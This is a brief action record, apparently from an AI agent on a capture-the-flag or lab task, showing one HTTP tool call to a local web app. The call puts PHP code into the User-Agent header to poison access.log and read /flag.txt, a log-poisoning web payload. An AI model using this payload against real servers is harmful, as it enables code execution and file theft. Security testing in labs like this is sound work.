# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 注入PHP代码到User-Agent以污染access.log","directly_call_identifier":"log_poison_ua_inject","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"User-Agent: \u003c?php echo file_get_contents('/flag.txt'); ?\u003e","method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"id":"log_poison_test","op":"doing"}]}
```

